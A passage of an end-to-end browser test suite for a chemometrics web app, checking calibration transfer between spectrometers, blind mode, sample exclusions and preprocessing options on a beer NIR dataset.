      await tp.isChecked("#transfer-same-response"),
      await tp.textContent("#transfer-same-response-text"),
    ],
    [true, true, false, "Score anyway: the secondary's Density (g/L) and the model's Original extract (% Plato) are the same quantity"],
  );
  await runTransfer(tp);
  const dens = await tr(tp);
  check(
    "transfer: another response: nothing scored (no RMSEP), the transfer runs; the spectra CSV keeps Density (g/L), the predictions CSV leaves measured and residuals empty",
    [
      dens.scored.length,
      dens.rmsep.untransferred,
      dens.transferred.every(Number.isFinite),
      /\(another response\)/.test(await tp.textContent("#transfer-table")),
      /Not scored: the secondary file's reference values are Density \(g\/L\)/.test(await tp.textContent("#transfer-text")),
      dens.spectraCsv.split("\n")[0].split(",")[2],
      dens.predictionsCsv.split("\n").slice(1, -1).every((line) => { const c = line.split(","); return c[4] === "" && c[7] === "" && c[8] === "" && c[6] !== ""; }),
    ],
    [0, null, true, true, true, "Density (g/L)", true],
  );
  // Score anyway: an explicit choice, in the code and in the predictions file.
  await tp.setChecked("#transfer-same-response", true);
  check("transfer: ticking Score anyway makes the result stale", (await tr(tp)).stale, true);
  await runTransfer(tp);
  const forced = await tr(tp);
  const forcedNote = forced.predictionsCsv.split("\n")[0].split(",").pop();
  check(
    "transfer: Score anyway scores the 20 test rows, says so in the text, the code (a comment) and the predictions CSV's reference_note",
    [
      forced.scored.length,
      Number.isFinite(forced.rmsep.transferred.rmse),
      /Reference values: scored although the units differ, confirmed by the user as the same quantity: the secondary file's Density \(g\/L\) as the model's Original extract \(% Plato\)/.test(await tp.textContent("#transfer-text")),
      /\/\/ Reference values: scored although the units differ, confirmed by the user/.test(forced.code),
      forcedNote,
      forced.predictionsCsv.split("\n").find((line) => line.startsWith("T1,")).includes("confirmed by the user as the same quantity"),
    ],
    [20, true, true, true, "reference_note", true],
  );
  // Only the name differs and the unit is written differently: scored, with a warning (no confirmation asked).
  const extract = await api(tp, `const d = new pw.Dataset({ ...second, responseName: "Extract", responseUnit: "%Plato" }); return pw.datasets.toCSV(d);`);
  await openSecondary("extract.csv", extract);
  check(
    "transfer: another secondary replaces the previous one's attachments; the option is reset",
    [/secondary\/extract\.csv/.test(await tp.textContent("#script-files")), /density\.csv|second-instrument\.csv|secondary-2/.test(await tp.textContent("#script-files")), await tp.isChecked("#transfer-same-response"), await tp.isVisible("#transfer-same-response"), await tr(tp)],
    [true, false, false, false, null],
  );
  await runTransfer(tp);
  const warned = await tr(tp);
  check(
    "transfer: Extract (%Plato) against Original extract (% Plato): scored with a warning, noted in the text and the predictions CSV",
    [
      /Note: the secondary file's reference values are Extract \(%Plato\) and the model predicts Original extract \(% Plato\): scored as the same quantity \(the same unit, written differently\)/.test(await tp.textContent("#transfer-file-status")),
      warned.scored.length,
      Number.isFinite(warned.rmsep.transferred.rmse),
      /Reference values: the secondary file's reference values are Extract/.test(await tp.textContent("#transfer-text")),
      warned.predictionsCsv.split("\n").find((line) => line.startsWith("T1,")).includes("scored as the same quantity"),
    ],
    [true, 20, true, true, true],
  );

  // JCAMP-DX secondary files with a reference table: on another axis unit (refused), and in nm (the code reads files["secondary/" + name]).
  const jdx = await api(tp, `const ids = ["C1","C2","C3","C4","C5","C6","C7","C8","C9","C10","T1","T2","T3","T4"];
     const w = second.window(410, 2240);
     return { axis: Array.from(w.axis), rows: ids.map((id) => ({ id, role: id[0] === "T" ? "test" : "calibration", y: w.row(id).reference, x: Array.from(w.row(id).spectrum) })) };`);
  const jdxTable = ["id,role,Original extract (% Plato)", ...jdx.rows.map((r) => `${r.id},${r.role},${r.y}`)].join("\n") + "\n";
  const jdxFiles = (units) => [...jdx.rows.map((r) => ({ name: `${r.id}.jdx`, mimeType: "chemical/x-jcamp-dx", buffer: Buffer.from(jcamp(r.id, jdx.axis, r.x, units)) })), { name: "references.csv", mimeType: "text/csv", buffer: Buffer.from(jdxTable) }];
  await tp.locator("#transfer-open").setInputFiles(jdxFiles("1/CM"));
  await tp.waitForFunction(() => /^Secondary spectra: 14 JCAMP-DX files/.test(document.getElementById("transfer-file-status").textContent));
  check(
    "transfer: secondary spectra in cm^-1 against a model in nm are refused, and Interpolate is not offered",
    [await tp.isEnabled("#transfer-run"), await tp.isVisible("#transfer-axis-note"), await tp.isVisible("#transfer-interpolate"), /The secondary axis is in cm\^-1 and the model's in nm/.test(await tp.textContent("#transfer-axis-note"))],
    [false, true, false, true],
  );
  const cmDigest = (await tp.evaluate(() => globalThis.patworksTransfer.secondary())).digest;
  await tp.locator("#transfer-open").setInputFiles(jdxFiles("NANOMETERS"));
  await tp.waitForFunction((d) => globalThis.patworksTransfer.secondary().digest !== d, cmDigest);
  await setMethod(tp, "DirectStandardization", { "#transfer-ds-bg": true });
  await runTransfer(tp);
  const jres = await tr(tp);
  check("transfer: JCAMP-DX secondary on the model's points: no interpolation, 10 standards, the 4 test spectra scored", [await tp.isVisible("#transfer-axis"), jres.standards.length, jres.scored], [false, 10, ["T1", "T2", "T3", "T4"]]);
  const jran = await runInCell(tp, jres.code);
  check(
    "transfer: the nm files replace the cm^-1 ones under secondary/ (no copies pile up); the code, run in the script cell, reads them as files[\"secondary/\" + name] and agrees",
    [(await tp.evaluate(() => globalThis.patworksTransfer.secondary())).prefix, (await tp.textContent("#script-files")).match(/secondary(-\d+)?\/C1\.jdx/g), /files\["secondary\/" \+ name\]/.test(jres.code), /files\["secondary\/references\.csv"\]/.test(jres.code), close(jran.secondaryTransferred, jres.rmsep.transferred.rmse), close(jran.primaryTest, jres.rmsep.primary.rmse)],
    ["secondary/", ["secondary/C1.jdx"], true, true, true, true],
  );

  // 6. Another model: MSC + 1st derivative (SG 15) with 5-PC PCR, DS on the example: page = API.
  await ready(tp, `${origin}/?pre=${encodeURIComponent("msc>sg(15,2,1)")}&model=pcr&lv=5`);
  await openCard(tp);
  await example(tp);
  await setMethod(tp, "DirectStandardization", { "#transfer-ds-bg": true });
  await runTransfer(tp);
  const pcr = await tr(tp);
  const pcrApi = await api(
    tp,
    `const cal = beer.role("calibration"), test = beer.role("test"), test2 = second.role("test");
     const model = await pw.pipeline(pw.msc(), pw.savgol({ window: 15, polyOrder: 2, derivative: 1 }), pw.pcr({ components: 5, scale: false, fitIntercept: true })).fit(cal);
     const ids = Array.from({ length: 10 }, (_, k) => "C" + (4 * k + 1));
     const t = await pw.directStandardization({ backgroundCorrection: true }).fit({ primary: cal.select(ids), secondary: second.select(ids) });
     const rmse = async (d) => (await pw.evaluate(test, await model.predict(d))).rmse;
     return { primary: await rmse(test), untransferred: await rmse(test2), transferred: await rmse(await t.transform(test2)) };`,
  );
  check(
    "transfer: MSC + SG(15, 2, 1) with 5-PC PCR, DS: the card's RMSEPs = patworks.js",
    [close(pcr.rmsep.primary.rmse, pcrApi.primary), close(pcr.rmsep.untransferred.rmse, pcrApi.untransferred), close(pcr.rmsep.transferred.rmse, pcrApi.transferred), /pw\.pcr\(\{ components: 5, scale: false, fitIntercept: true \}\)/.test(pcr.code)],
    [true, true, true, true],
  );
  await tc.close();

  // 6b. Exclusions: a sample (C5) and a variable range (1330-1400 nm). Standards and Kennard-Stone use the model's
  // calibration rows and kept variables; an excluded sample is not counted as fitted.
  {
    const xc = await browser.newContext({ ...devices["iPad (gen 7) landscape"] });
    const xp = await xc.newPage();
    xp.on("pageerror", (error) => errors.push(`transfer exclusions: ${error.message}`));
    xp.on("console", (message) => message.type() === "error" && errors.push(`transfer exclusions: ${message.text()}`));
    await ready(xp, `${origin}/?lv=4`);
    await xp.locator("#curation-form-panel summary").tap();
    await xp.selectOption("#exclude-id", "C5");
    await xp.locator("#exclude-id-button").tap();
    await xp.fill("#range-from", "1330");
    await xp.fill("#range-to", "1400");
    await xp.locator("#exclude-range-button").tap();
    await openCard(xp);
    await example(xp);
    check(
      "transfer exclusions: the README's list holds C5, now excluded: refused; every common id: 39",
      [await xp.isEnabled("#transfer-run"), await xp.textContent("#transfer-std-note")],
      [false, 'Read 10 ids: "C1", "C5", "C9", "C13", "C17", "C21", "C25", …, "C37". "C5" is not a calibration sample of the model in the secondary file (outside its test rows); standards must be both.'],
    );
    await xp.selectOption("#transfer-std-mode", "ks");
    await xp.fill("#transfer-std-count", "8");
    await setMethod(xp, "SpectralSpaceTransform", { "#transfer-sst-components": 4 });
    await runTransfer(xp);
    const ex = await tr(xp);
    const exApi = await xp.evaluate(async () => {
      const pw = await import(new URL("patworks.js", location.href).href);
      const cal = (await pw.datasets.load("beer")).role("calibration");
      const ids = cal.ids.filter((id) => id !== "C5");
      // The kept variables, cut by hand: Kennard-Stone on them is the card's choice.
      const keep = [...cal.axis.keys()].filter((j) => cal.axis[j] < 1330 || cal.axis[j] > 1400);
      const X = new Float64Array(cal.rows * keep.length);
      for (let i = 0; i < cal.rows; i++) keep.forEach((j, k) => (X[i * keep.length + k] = cal.X[i * cal.cols + j]));
      const kept = new pw.Dataset({ ...cal, axis: Float64Array.from(keep, (j) => cal.axis[j]), X });
      return (await pw.selectSamples(kept, { count: 8, method: "kennard-stone", included: ids })).ids;
    });
    const exRan = await AsyncRun(xp, ex.code);
    check(
      "transfer exclusions: Kennard-Stone on the 39 model rows and the kept variables (= selectSamples on them); the code uses selectRange and agrees",
      [ex.standards, ex.standards.includes("C5"), /steps: \[pw\.selectRange\(\{ ranges: /.test(ex.code), /without the excluded variables/.test(await xp.textContent("#transfer-std-note")), close(exRan.rmsep.secondaryTransferred, ex.rmsep.transferred.rmse), exRan.standards],
      [exApi, false, true, true, true, exApi],
    );
    // A secondary file of calibration beers only: the scored rows are the non-standards, C5 among them but not counted as fitted.
    const conly = await api(xp, `return pw.datasets.toCSV(second.role("calibration"));`);
    await xp.locator("#transfer-open").setInputFiles({ name: "calibration-only.csv", mimeType: "text/csv", buffer: Buffer.from(conly) });
    await xp.waitForFunction(() => /calibration-only\.csv/.test(document.getElementById("transfer-file-status").textContent));
    await xp.selectOption("#transfer-std-mode", "list");
    await xp.fill("#transfer-std-ids", "C1\nC9\nC13\nC17\nC21\nC25\nC29\nC33\nC37");
    await runTransfer(xp);
    const co = await tr(xp);
    check(
      "transfer exclusions: one id per line; 31 scored (C5 included), 30 of them counted as the model's calibration samples",
      [co.standards.length, co.scored.length, co.scored.includes("C5"), /30 of the 31 scored beers are calibration samples of the model/.test(await xp.textContent("#transfer-text"))],
      [9, 31, true, true],
    );
    await xc.close();
  }

  // 6c. A study switch with a secondary loaded: mid-run, then idle. Then, in a CSV study, a secondary file of the
  // same name as the primary file is attached under "secondary/", and the code run in the script cell reads it.
  {
    const sc = await browser.newContext({ ...devices["iPad (gen 7) landscape"] });
    const sp = await sc.newPage();
    sp.on("pageerror", (error) => errors.push(`transfer switch: ${error.message}`));
    sp.on("console", (message) => message.type() === "error" && errors.push(`transfer switch: ${message.text()}`));
    await ready(sp, `${origin}/?lv=4`);
    await openCard(sp);
    await example(sp);
    await runTransfer(sp);
    const fx = await api(sp, `return { beer: pw.datasets.toCSV(beer), second: pw.datasets.toCSV(second), other: pw.datasets.toCSV(beer.window(400, 2000)) };`);
    const openStudy = async (name, text) => {
      await sp.locator("#spectra-open").setInputFiles({ name, mimeType: "text/csv", buffer: Buffer.from(text) });
      await sp.waitForFunction((n) => document.getElementById("file-status").textContent.startsWith(`Opened ${n}`), name, { timeout: 30000 });
      await idle(sp);
    };
    await sp.evaluate(() => globalThis.patworksTransfer.slowWorker(60000));
    await sp.locator("#transfer-run").tap();
    await sp.waitForFunction(() => globalThis.patworksTransfer.running() === "transfer");
    await openStudy("primary.csv", fx.beer);
    check(
      "transfer switch: a study opened mid-run stops the run and drops the secondary spectra and the result, and says so",
      [
        await sp.evaluate(() => [globalThis.patworksTransfer.running(), globalThis.patworksTransfer.secondary(), globalThis.patworksTransfer.result()]),
        /^Stopped after .*: another study was opened, so the secondary spectra and the results were dropped\.$/.test(await sp.textContent("#transfer-status")),
        await sp.isVisible("#transfer-result"),
        await sp.textContent("#transfer-file-status"),
        await sp.isVisible("#transfer-example"),
        await sp.textContent("#transfer-code"),
      ],
      [[null, null, null], true, false, "The secondary spectra were for another study and were dropped; open them again for this one.", false, ""],
    );
    await sp.evaluate(() => globalThis.patworksTransfer.slowWorker(0));
    await sp.locator("#transfer-open").setInputFiles({ name: "primary.csv", mimeType: "text/csv", buffer: Buffer.from(fx.second) });
    await sp.waitForFunction(() => /^Secondary spectra: primary\.csv/.test(document.getElementById("transfer-file-status").textContent));
    await sp.selectOption("#lv", "4");
    await sp.selectOption("#transfer-std-mode", "all");
    await runTransfer(sp);
    const same = await tr(sp);
    const sameRan = await runInCell(sp, same.code);
    check(
      "transfer switch: a secondary named like the primary file is attached as files[\"secondary/primary.csv\"]; the code reads it and gives the card's numbers",
      [
        (await sp.evaluate(() => globalThis.patworksTransfer.secondary())).prefix,
        /files\["secondary\/primary\.csv"\]/.test(same.code),
        /secondary\/primary\.csv/.test(await sp.textContent("#script-files")),
        close(sameRan.secondaryTransferred, same.rmsep.transferred.rmse),
        close(sameRan.secondaryAsMeasured, same.rmsep.untransferred.rmse),
        same.rmsep.untransferred.rmse.toFixed(4),
      ],
      ["secondary/", true, true, true, true, "4.7086"],
    );
    // The same file again: the same attachment (bytes compared), no second copy.
    await sp.locator("#transfer-open").setInputFiles({ name: "primary.csv", mimeType: "text/csv", buffer: Buffer.from(fx.second) });
    await sp.waitForFunction(() => /^Secondary spectra: primary\.csv/.test(document.getElementById("transfer-file-status").textContent));
    check("transfer switch: opening the same secondary file again reuses its attachment", [(await sp.evaluate(() => globalThis.patworksTransfer.secondary())).prefix, (await sp.textContent("#script-files")).match(/secondary(-\d+)?\/primary\.csv/g).length], ["secondary/", 1]);
    await openStudy("other.csv", fx.other);
    check(
      "transfer switch: a study opened while idle drops the result without a stale \"Done\"",
      [await sp.textContent("#transfer-status"), await sp.isVisible("#transfer-result"), await sp.evaluate(() => globalThis.patworksTransfer.secondary())],
      ["", false, null],
    );
    await sc.close();
  }

  // 7. Blind mode: the worker gets no test or secondary reference; RMSEP hidden, no log, no test number;
  // exports without test references; locking shows the numbers and logs the transfer once.
  const bc = await browser.newContext({ ...devices["iPad (gen 7) landscape"] });
  const bp = await bc.newPage();
  bp.on("pageerror", (error) => errors.push(`transfer blind: ${error.message}`));
  bp.on("console", (message) => message.type() === "error" && errors.push(`transfer blind: ${message.text()}`));
  await ready(bp, `${origin}/?blind=1&lv=4`);
  await openCard(bp);
  await example(bp);
  const exposures = async () => (await bp.evaluate(() => globalThis.patworksPage.state())).exposures;
  const before = (await exposures()).length;
  await setMethod(bp, "DirectStandardization", { "#transfer-ds-bg": true });
  await runTransfer(bp);
  const sent = await bp.evaluate(() => globalThis.patworksTransfer.lastSent());
  const hiddenResult = await tr(bp);
  const blindCard = await bp.textContent("#transfer-card");
  check(
    "transfer blind: the worker gets the 40 calibration rows' references only (no test or secondary reference); RMSEP not computed, hidden; nothing logged",
    [sent.primaryIds.length, sent.primaryRoles.every((r) => r === "calibration"), sent.primaryTestIds.length, sent.primaryTestReferences, sent.secondaryIds.length, sent.secondaryReferences, hiddenResult.rmsep, (await exposures()).length - before, await bp.textContent("#tile-rmsep")],
    [40, true, 20, 0, 60, 0, null, 0, "hidden"],
  );
  check("transfer blind: the card shows no test number (0.7922, 4.7086, 0.7474 nowhere) and says why", [/0\.792|4\.708|0\.747/.test(blindCard), (await bp.locator("#transfer-table td.hidden-value").count()), /Blind: RMSEP over test reference values/.test(blindCard)], [false, 6, true]);
  const blindCsv = { spectra: hiddenResult.spectraCsv.split("\n"), predictions: hiddenResult.predictionsCsv.split("\n") };
  check(
    "transfer blind: the exports leave test references empty (T rows) and keep calibration ones",
    [blindCsv.spectra.find((l) => l.startsWith("T1,")).split(",")[2], blindCsv.spectra.find((l) => l.startsWith("C2,")).split(",")[2] !== "", blindCsv.predictions.find((l) => l.startsWith("T1,")).split(",").slice(4, 9).map((c) => c !== ""), blindCsv.predictions.find((l) => l.startsWith("C2,")).split(",")[4] !== ""],
    ["", true, [false, true, true, false, false], true],
  );
  // A secondary file whose test beers are marked calibration: still test references (their ids are the page's test set).
  const roles = await bp.evaluate(async () => {
    const pw = await import(new URL("patworks.js", location.href).href);
    await pw.load();
    const beer = await pw.datasets.load("beer");
    return { relabelled: pw.datasets.toCSV(new pw.Dataset({ ...beer, roles: beer.roles.map(() => "calibration") })), conly: pw.datasets.toCSV(beer.role("calibration")) };
  });
  const openBlind = async (name, text) => {
    await bp.locator("#transfer-open").setInputFiles({ name, mimeType: "text/csv", buffer: Buffer.from(text) });
    await bp.waitForFunction((n) => document.getElementById("transfer-file-status").textContent.includes(n), name);
  };
  await openBlind("relabelled.csv", roles.relabelled);
  await bp.selectOption("#transfer-std-mode", "list");
  await bp.fill("#transfer-std-ids", "C1, C5, C9, C13, C17, C21, C25, C29, C33, C37");
  await runTransfer(bp);
  const relabelled = await tr(bp);
  check(
    "transfer blind: T beers marked calibration in the secondary file are scored but count as test: RMSEP hidden, not computed, nothing logged",
    [relabelled.scored.length, relabelled.scored.filter((id) => id.startsWith("T")).length, relabelled.rmsep, await bp.locator("#transfer-table td.hidden-value").count(), (await exposures()).length - before, (await bp.evaluate(() => globalThis.patworksTransfer.lastSent())).secondaryReferences],
    [50, 20, null, 6, 0, 0],
  );
  await openBlind("calibration-only.csv", roles.conly);
  await runTransfer(bp);
  const conlyBlind = await tr(bp);
  check(
    "transfer blind: a scored set of calibration beers only is shown while blind (calibration references), the primary test RMSEP hidden; nothing logged",
    [conlyBlind.scored.every((id) => id.startsWith("C")), conlyBlind.rmsep.primary, Number.isFinite(conlyBlind.rmsep.transferred.rmse), await bp.locator("#transfer-table td.hidden-value").count(), (await exposures()).length - before],
    [true, undefined, true, 2, 0],
  );
  // Back to the example for the lock below.
  await example(bp);
  await setMethod(bp, "DirectStandardization", { "#transfer-ds-bg": true });
  await runTransfer(bp);
  await bp.locator("#reveal").tap();
  await bp.evaluate(() => globalThis.patworksTransfer.scored());
  await bp.waitForFunction(() => /0\.7474/.test(document.getElementById("transfer-table").textContent));
  const log = await exposures();
  const transferEntries = log.filter((e) => e.key.includes("|transfer:"));
  check(
    "transfer blind: locking shows the RMSEPs and logs the transfer as seen after locking, naming model and transfer",
    [(await tr(bp)).rmsep.transferred.rmse.toFixed(4), log.slice(before).map((e) => e.how), transferEntries.length, /^Calibration transfer to the simulated second instrument, DS \(background correction\), 10 standards, RMSEP on 20: SNV, 400–2250 nm, 4 LV/.test(transferEntries[0]?.model ?? "")],
    ["0.7474", ["locked", "seen after locking"], 1, true],
  );
  // A redraw of the same model (the Test set box) after the transfer's entry: the page does not log its model again.
  await bp.setChecked("#show-test", false);
  await bp.setChecked("#show-test", true);
  check("transfer blind: the transfer's entry does not make the page log the same model again", (await exposures()).slice(before).map((e) => e.how), ["locked", "seen after locking"]);
  await bp.selectOption("#lv", "5");
  await bp.selectOption("#lv", "4");
  const after = await exposures();
  check(
    "transfer blind: redrawing does not log the transfer again; the page logs its own models as before",
    [after.filter((e) => e.key.includes("|transfer:")).length, after.slice(before).map((e) => e.how)],
    [1, ["locked", "seen after locking", "seen after locking", "seen after locking"]],
  );
  await bc.close();

  // 8. iPad portrait: the card fits the width.
  const pc = await browser.newContext({ ...devices["iPad (gen 7)"] });
  const pp = await pc.newPage();
  pp.on("pageerror", (error) => errors.push(`transfer portrait: ${error.message}`));
  await ready(pp, `${origin}/?lv=4`);
  await openCard(pp);
  await example(pp);
  await runTransfer(pp);
  check(
    "transfer: in iPad portrait the card fits its width (no sideways scrolling) and shows its result",
    await pp.evaluate(() => {
      const card = document.getElementById("transfer-card");
      return [card.scrollWidth <= card.clientWidth + 1, document.documentElement.scrollWidth <= window.innerWidth + 1, !document.getElementById("transfer-result").hidden];
    }),
    [true, true, true],
  );
  await pc.close();
}

// ---------------------------------------------------------------- preprocessing card, later steps
// The spike filters (Hampel, moving median), the linear baseline, band,
// peak, vector and range normalisation, the Whittaker smoother and the
// moving mean: each choice on the card with its options, links round-trip,
// the numbers equal patworks.js, Run it here agrees, blind-mode keys and
// words name them, Save / Open round-trips them (version 4, which a page
// with the first card refuses), a band outside the window is refused with
// the reason, and the card keeps one row on iPads.
{
  const lsContext = await browser.newContext({ ...devices["iPad (gen 7) landscape"] });
  const ls = await lsContext.newPage();
  ls.on("pageerror", (error) => errors.push(`prep later: ${error.message}`));
  ls.on("console", (message) => message.type() === "error" && errors.push(`prep later: ${message.text()}`));
  const ready = async (url) => {
    await ls.goto(url);
    await ls.waitForFunction(() => globalThis.patworksPage && document.getElementById("tile-rmsecv").textContent !== "–");
    await idle(ls);
  };
  const token = () => ls.evaluate(() => globalThis.patworksPage.state().preprocess);
  const optionsShown = () => ls.evaluate(() => [...document.querySelectorAll("#prep-card .inline-field")].filter((field) => !field.hidden).map((field) => field.querySelector("select, input").id));
  const saveFile = async () => {
    const [file] = await Promise.all([ls.waitForEvent("download"), ls.locator("#analysis-save").tap()]);
    return JSON.parse(await readFile(await file.path(), "utf8"));
  };
  await ready(`${origin}/?lv=4`);
  check("prep later: the card has five slots, Spikes first; the default is still SNV (4 LV: RMSECV 1.186)", [await ls.locator(".prep-slot .prep-name").allTextContents(), await token(), await ls.textContent("#tile-rmsecv")], [["Spikes", "Baseline", "Scatter, normalise", "Smoothing, derivative", "Scaling"], "snv", "1.186"]);
  // Each new choice with its options (the band and the peak start inside the window, 400-2250 nm).
  const steps = [
    ["#pre-spikes", "hampel", "hampel(7,3)>snv", ["pre-spike-window", "pre-hampel-k"]],
    ["#pre-spike-window", "11", "hampel(11,3)>snv", ["pre-spike-window", "pre-hampel-k"]],
    ["#pre-hampel-k", "5", "hampel(11,5)>snv", ["pre-spike-window", "pre-hampel-k"]],
    ["#pre-spikes", "median", "median(5)>snv", ["pre-spike-window"]],
    ["#pre-spike-window", "3", "median(3)>snv", ["pre-spike-window"]],
    ["#pre-spikes", "hampel", "hampel(11,5)>snv", ["pre-spike-window", "pre-hampel-k"]],
    ["#pre-baseline", "linear", "hampel(11,5)>linear>snv", ["pre-spike-window", "pre-hampel-k"]],
    ["#pre-spikes", "none", "linear>snv", []],
    ["#pre-scatter", "band", "linear>band(1232,1418)", ["pre-band-start", "pre-band-end"]],
    ["#pre-scatter", "peak", "linear>peak(1326)", ["pre-peak-point"]],
    ["#pre-scatter", "vector", "linear>vector(2)", ["pre-vector-norm"]],
    ["#pre-vector-norm", "1", "linear>vector(1)", ["pre-vector-norm"]],
    ["#pre-scatter", "range", "linear>range(minmax)", ["pre-range-to"]],
    ["#pre-range-to", "max", "linear>range(max)", ["pre-range-to"]],
    ["#pre-filter", "whittaker", "linear>range(max)>whittaker(1e3)", ["pre-range-to", "pre-whittaker-lambda"]],
    ["#pre-whittaker-lambda", "6", "linear>range(max)>whittaker(1e6)", ["pre-range-to", "pre-whittaker-lambda"]],
    ["#pre-whittaker-lambda", "gcv", "linear>range(max)>whittaker(gcv)", ["pre-range-to", "pre-whittaker-lambda", "pre-whittaker-scope"]],
    ["#pre-whittaker-scope", "calibration", "linear>range(max)>whittaker(gcv,cal)", ["pre-range-to", "pre-whittaker-lambda", "pre-whittaker-scope"]],
    ["#pre-whittaker-lambda", "cv", "linear>range(max)>whittaker(cv,cal)", ["pre-range-to", "pre-whittaker-lambda", "pre-whittaker-scope"]],
    ["#pre-filter", "mean", "linear>range(max)>mean(5)", ["pre-range-to", "pre-mean-window"]],
    ["#pre-mean-window", "9", "linear>range(max)>mean(9)", ["pre-range-to", "pre-mean-window"]],
    ["#pre-filter", "whittaker", "linear>range(max)>whittaker(cv,cal)", ["pre-range-to", "pre-whittaker-lambda", "pre-whittaker-scope"]],
    ["#pre-scatter", "snv", "linear>snv>whittaker(cv,cal)", ["pre-whittaker-lambda", "pre-whittaker-scope"]],
  ];
  const stepResults = [];
  for (const [select, value, wanted, shown] of steps) {
    await ls.selectOption(select, value);
    const [got, options] = [await token(), await optionsShown()];
    if (got !== wanted || JSON.stringify(options) !== JSON.stringify(shown)) stepResults.push(`${select}=${value}: ${got} ${JSON.stringify(options)}`);
  }
  check(`prep later: ${steps.length} choices on the card each give their token and show only their options`, stepResults, []);
  check(
    "prep later: the summary names the Whittaker λ chosen on the calibration rows as refitted in each fold",
    await ls.textContent("#prep-summary"),
    "Linear baseline (through the end points), then SNV, then Whittaker smoothing (one λ chosen by CV on the calibration rows), then mean-centring, then PLS. The Whittaker λ is refitted in each CV fold. SNV refuses flat spectra.",
  );
  // Typed band ends snap to the window's axis (2 nm on beer), in order.
  await ls.selectOption("#pre-scatter", "band");
  await ls.fill("#pre-band-start", "1301");
  await ls.locator("#pre-band-start").press("Tab");
  await ls.fill("#pre-band-end", "1101.2");
  await ls.locator("#pre-band-end").press("Tab");
  check("prep later: typed band ends snap to axis values and come in order", [await token(), await ls.inputValue("#pre-band-start"), await ls.inputValue("#pre-band-end")], ["linear>band(1102,1300)>whittaker(cv,cal)", "1102", "1300"]);
  // The fields show exactly the token's values once an edit is done, and the line under the card says what was changed.
  const fields = () => ls.evaluate(() => [globalThis.patworksPage.state().preprocess, document.getElementById("pre-band-start").value, document.getElementById("pre-band-end").value, document.getElementById("prep-summary").textContent]);
  await ready(`${origin}/?lv=4&pre=${encodeURIComponent("band(1100,1300)")}`);
  await ls.fill("#pre-band-end", "1001");
  await ls.locator("#pre-band-end").press("Enter");
  const endFirst = await fields();
  check(
    "prep later: typing the end first, below the start (1001, Enter): the ends swap and snap, the fields show the token's band, the line says so",
    [endFirst[0], endFirst[1], endFirst[2], /1001 nm is not a value of the axis; the nearest, 1000 nm, is used\. The two ends were swapped so that from is below to: 1000–1100 nm\.$/.test(endFirst[3])],
    ["band(1000,1100)", "1000", "1100", true],
  );
  await ls.fill("#pre-band-start", "1500");
  await ls.locator("#pre-band-end").tap();
  const startBeyond = await fields();
  check("prep later: typing a start beyond the end, then tapping the end field: the fields read the swapped band at once", startBeyond.slice(0, 3), ["band(1100,1500)", "1100", "1500"]);
  await ls.locator("#tile-rmsecv").tap();
  await ls.fill("#pre-band-start", "0");
  await ls.locator("#pre-band-start").press("Enter");
  const snapped = await fields();
  check(
    "prep later: a typed 0 (outside the window) snaps to the window's first wavelength, shown in the field while it still has the focus",
    [snapped[0], snapped[1], await ls.evaluate(() => document.activeElement.id), /0 nm is outside the window \(400–2250 nm\); its nearest end, 400 nm, is used\.$/.test(snapped[3])],
    ["band(400,1500)", "400", "pre-band-start", true],
  );
  check(
    "prep later: every control of the card is at least 44 px tall on an iPad, with a label",
    await ls.evaluate(() =>
      [...document.querySelectorAll("#prep-card select, #prep-card input")]
        .filter((control) => control.offsetParent !== null)
        .filter((control) => control.getBoundingClientRect().height < 44 || control.getBoundingClientRect().width < 44 || !(control.labels?.length || control.getAttribute("aria-label")))
        .map((control) => control.id),
    ),
    [],
  );

  // The numbers equal patworks.js for a few chains (cross-validation, test predictions).
  const apiGap = (calls, lv) =>
    ls.evaluate(
      async ([calls, lv]) => {
        const pw = await import("./patworks.js");
        await pw.load();
        const beer = await pw.datasets.load("beer");
        const template = pw.pipeline(...calls.map(([fn, options]) => (options ? pw[fn](options) : pw[fn]())), pw.pls({ components: lv, scale: false }));
        const cv = await pw.crossValidate(template, beer.role("calibration"), { method: "venetian", folds: 5 });
        const fitted = await template.fit(beer.role("calibration"));
        const test = (await fitted.predict(beer.role("test"))).values;
        fitted.dispose();
        const page = globalThis.patworksPage.numbers();
        let worst = Math.abs(cv.rmse - page.rmsecv);
        cv.predictions.values.forEach((v, i) => (worst = Math.max(worst, Math.abs(v - page.outOfFold[i]))));
        test.forEach((v, i) => (worst = Math.max(worst, Math.abs(v - page.testPredictions[i]))));
        return worst;
      },
      [calls, lv],
    );
  const chains = [
    ["hampel(7,3)>snv", [["hampel", { window: 7, threshold: 3 }], ["snv"]]],
    ["median(5)>linear>band(1100,1300)>whittaker(gcv,cal)>autoscale", [["medianFilter", { window: 5 }], ["linearBaseline"], ["bandNormalize", { start: 1100, end: 1300 }], ["whittaker", { lambda: "gcv", lambdaScope: "calibration" }], ["standardScale"]]],
    ["peak(1200)>mean(7)", [["peakNormalize", { point: 1200 }], ["meanFilter", { window: 7 }]]],
    ["vector(2)>whittaker(1e3)>pareto", [["vectorNormalize", { lNorm: 2 }], ["whittaker", { lambda: 1000 }], ["paretoScale"]]],
  ];
  const gaps = [];
  for (const [chain, calls] of chains) {
    await ready(`${origin}/?lv=4&pre=${encodeURIComponent(chain)}`);
    gaps.push([await token(), (await apiGap(calls, 4)) <= 1e-9]);
  }
  check("prep later: links open their chain, and the cross-validation and test predictions equal pw.crossValidate and a fitted pipeline (≤ 1e-9)", gaps, chains.map(([chain]) => [chain, true]));
  await ls.locator("#code-panel summary").tap();
  check(
    "prep later: the code writes the chain with patworks.js",
    /pw\.pipeline\(pw\.vectorNormalize\(\{ lNorm: 2 \}\), pw\.whittaker\(\{ lambda: 1e3 \}\), pw\.paretoScale\(\), pw\.pls\(\{ components: 4, scale: false \}\)\)/.test(await ls.textContent("#code")),
    true,
  );
  await ls.locator("#code-run").tap();
  await ls.waitForFunction(() => /results|failed/.test(document.getElementById("code-status").textContent));
  check("prep later: Run it here agrees with the page for that chain", /^Same results/.test(await ls.textContent("#code-status")), true);
  const recipe = JSON.stringify(JSON.parse(await ls.textContent("#recipe")));
  check("prep later: the recipe lists the resolved steps in order", ["VectorNormalizer", "WhittakerFilter", "ParetoScaler"].map((step) => recipe.indexOf(`"${step}"`)).every((at, k, all) => at > 0 && (k === 0 || at > all[k - 1])), true);

  // Save and open: version 4 (the first card's page refuses it), every setting back, every prediction the same.
  await ready(`${origin}/?lv=4&pre=${encodeURIComponent("median(5)>linear>band(1100,1300)>whittaker(gcv,cal)>autoscale")}`);
  const laterFile = await saveFile();
  const openLater = async (json, name) => {
